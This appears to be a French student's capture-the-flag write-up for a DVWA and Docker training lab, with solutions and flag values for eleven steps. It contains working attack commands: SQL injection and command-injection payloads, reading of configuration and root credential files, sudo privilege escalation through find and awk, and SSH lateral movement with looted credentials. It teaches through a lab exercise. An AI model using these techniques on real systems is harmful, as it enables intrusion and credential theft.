# CTF — suivi (eleve-21 Nguimdo Wilfrid) — DÉMARCHE + flag + preuve

## F1 — Reconnaissance — FLAG{recon_e21_2b69be} — [F1-recon-robots.png] — 5 pts
Démarche : réflexe de reconnaissance web. On consulte le fichier `robots.txt`
(curl -s .../robots.txt) et les en-têtes HTTP (curl -sI). Le robots.txt contient
un commentaire avec le flag, ET révèle un dossier "interdit" /dev_backup (piste F2).
Leçon : robots.txt + en-têtes sont les premiers endroits à regarder.

## F2 — Ressource non référencée — FLAG{hidden_e21_11dad8} — [F2-dev_backup.png] — 8 pts
Démarche : on suit la piste donnée par robots.txt (/dev_backup/). Le dossier a le
"directory listing" activé (mauvaise config) : on voit son contenu, dont flag.txt.
curl -s .../dev_backup/flag.txt → le flag.
Leçon : un répertoire listé = fuite ; toujours ouvrir les dossiers révélés.

## F5 — Secrets de configuration — FLAG{config_e21_b77631} — [F5-config-file-read.png] — 8 pts
Démarche (propre, via RCE) : avec l'exécution de code obtenue (Command Injection),
on lit le fichier de configuration du site :
  127.0.0.1; cat /var/www/html/config/config.inc.php
  (ou  127.0.0.1; grep -rin flag /var/www/html/config/ )
Le fichier contient les identifiants de la base ET un commentaire avec le flag.
(Indice repéré au départ : le flag fuyait aussi en commentaire en haut de page.)
Leçon : les fichiers de config regroupent les secrets (identifiants DB + ici le flag) ;
un RCE permet de les lire directement — d'où l'étape "Secrets de configuration".

## F3 — Base de données — FLAG{sqli_e21_a740b6} — [F3-sqli-ctf_secret.png] — 12 pts
Démarche : injection SQL (page SQL Injection, Low). UNION-based.
1) Lister les tables (information_schema) : le compte web est LIMITÉ, l'inventaire
   ne montre que users/guestbook, la table du flag n'y apparait pas.
2) Comme l'inventaire est bridé, on devine un nom plausible : 'ctf_secret'.
3) Extraction : 1' UNION SELECT flag, id FROM ctf_secret -- -
Incident résolu : la table avait disparu (un 'Create/Reset Database' de DVWA l'efface) ;
on a relancé le conteneur (docker compose restart dmz-web) pour re-semer le flag.
Leçon : l'inventaire SQL ne montre que ce que le compte peut voir ; quand il est
bridé, on tente des noms de tables probables. Comprendre l'état de l'environnement
(un reset applicatif efface des données) fait partie de la démarche.

## F4 — Premier accès serveur — FLAG{foothold_e21_02115b} — [F4-rce-foothold.png] — 12 pts
Démarche : injection de commande (page Command Injection). On confirme le RCE avec
`127.0.0.1; id` (uid=33 www-data), puis on énumère le système :
`127.0.0.1; find / -iname '*flag*' 2>/dev/null`. Parmi le bruit, on relie le nom au
contexte : /var/www/.foothold.flag ("foothold" = premier accès). cat → le flag.
Leçon : un RCE donne un pied sur la machine ; on énumère puis on trie signal/bruit
en reliant le nom du fichier à l'étape visée.
## F6 — Compte admin serveur (root) — FLAG{root_e21_dbb450} — [F6-F7-root-listing.png + F6-F7-root-flags.png] — 15 pts
Démarche : élévation de privilèges via GTFOBins. Depuis le RCE www-data
(Command Injection), on vérifie les droits sudo :
  127.0.0.1; sudo -l   → (root) NOPASSWD: /usr/bin/find
`find` lancé en sudo peut exécuter n'importe quelle commande en root via -exec.
1) On liste /root (interdit à www-data, prouve qu'on est bien root) :
   127.0.0.1; sudo find /root -type f -exec ls -la {} \;
2) On lit les flags :
   127.0.0.1; sudo find /root -name '*flag*' -exec cat {} \;
   → /root/root.flag (22 o)        = FLAG{root_e21_dbb450}     (F6)
   → /root/.ctf/hidden.flag (26 o) = FLAG{rootloot_e21_cd087f} (F7)
Leçon : un binaire sudo NOPASSWD mal choisi = root complet. `find -exec` est le
vecteur GTFOBins classique. root.flag = le flag du compte administrateur.

## F7 — Butin administrateur — FLAG{rootloot_e21_cd087f} — [F6-F7-root-flags.png] — 8 pts
Démarche : même accès root (voir F6). Le "butin" est un fichier caché dans /root :
/root/.ctf/hidden.flag, lu via le même `sudo find ... -exec cat`.
Butin opérationnel récupéré : /root/notes.txt (lu via sudo find -exec cat) contient
les identifiants de rebond -> voir loot-interne.md + capture F7-loot-notes-creds.png :
  hote=srv-internal  user=svc  pass=Svc-e21-bf331dd7   (= clé de la Partie B)
Leçon : sur une machine compromise, le /root contient le butin ET les secrets
opérationnels (creds) qui ouvrent la suite du réseau.
## F8 — Accès réseau interne — FLAG{net_e21_63dc49} — [F8-topologie-ip-route.png + F8-nmap-srv-internal.png + F8-F9-ssh-banner-login.png] — 6 pts
Démarche : 1) Recon interne depuis le RCE de srv-dmz (ip addr / ip route) : srv-dmz a
2 cartes (eth0 172.19.0.2 DMZ, eth1 172.18.0.3 interne) ; srv-internal = 172.18.0.2 sur
172.18.0.0/16. 2) En contexte réel ce sous-réseau n'est joignable que par srv-dmz -> on
monterait un PIVOT Ligolo (Jour 3). Ici lab mono-VM : les 2 réseaux sont des bridges Docker
de l'hôte, donc Kali route déjà vers 172.18.0.0/16 (ping 172.18.0.2 OK). 3) nmap -sV 172.18.0.2
-> seul 22/ssh ouvert (OpenSSH 9.7). Le flag F8 est affiché dans la BANNIERE SSH (pré-auth),
visible dès la connexion : FLAG{net_e21_63dc49}.
Leçon : atteindre un réseau isolé = rôle du rebond (pivot) ; une bannière de service est une
fuite d'info classique à lire pendant la recon.

## F9 — Accès serveur interne — FLAG{svc_e21_0be8b6} — [F8-F9-ssh-banner-login.png + F9-user-flag.png] — 10 pts
Démarche : SSH avec les creds du butin -> ssh svc@172.18.0.2 / Svc-e21-bf331dd7.
(Incident bénin : clé d'hôte changée car conteneur recréé -> ssh-keygen -R 172.18.0.2 puis re-co, 'yes'.)
Shell obtenu : uid=1000(svc) sur srv-internal (Alpine). Flag dans le home : cat user.flag -> FLAG{svc_e21_0be8b6}.
Leçon : des identifiants trouvés en butin (notes.txt côté srv-dmz) rejouent tels quels en SSH
sur une autre machine = mouvement latéral. Toujours fouiller le home (dont fichiers cachés).
## F10 — Admin serveur interne — FLAG{introot_e21_3b509e} — [F10-sudo-l-awk.png + F10-root-awk-id.png + F10-root-flag.png] — 12 pts
Démarche : élévation de privilèges sur srv-internal (Alpine). Énumération : pas de doas
(not found) ; `sudo -l` -> (root) NOPASSWD: /usr/bin/awk. awk possède system() qui exécute
une commande système -> on l'exploite (GTFOBins) :
  sudo awk 'BEGIN {system("/bin/sh")}'   -> shell root (id => uid=0(root)).
Puis : cat /root/root.flag -> FLAG{introot_e21_3b509e}.
Leçon : même principe que le find sur srv-dmz : un binaire autorisé en sudo NOPASSWD qui
sait lancer une sous-commande (find, awk, vi, etc.) = root. Réflexe GTFOBins.

## F11 — Butin final — FLAG{final_e21_b79e83} — [F11-final-flag.png] — 4 pts
Démarche : toujours en root sur srv-internal, on explore le dossier caché /root/.secret/
(ls -la) qui contient final.flag, lu avec cat -> FLAG{final_e21_b79e83}.
Leçon : une fois root, fouiller les dossiers cachés du home admin (.secret, .ssh, etc.) ;
le "butin final" récompense la persévérance dans l'énumération post-exploitation.

## ===== BILAN : 11/11 flags — 100/100 points =====
PARTIE A (web + srv-dmz) : F1 recon_e21_2b69be / F2 hidden_e21_11dad8 / F3 sqli_e21_a740b6 /
  F4 foothold_e21_02115b / F5 config_e21_b77631 / F6 root_e21_dbb450 / F7 rootloot_e21_cd087f
PARTIE B (rebond + srv-internal) : F8 net_e21_63dc49 / F9 svc_e21_0be8b6 /
  F10 introot_e21_3b509e / F11 final_e21_b79e83
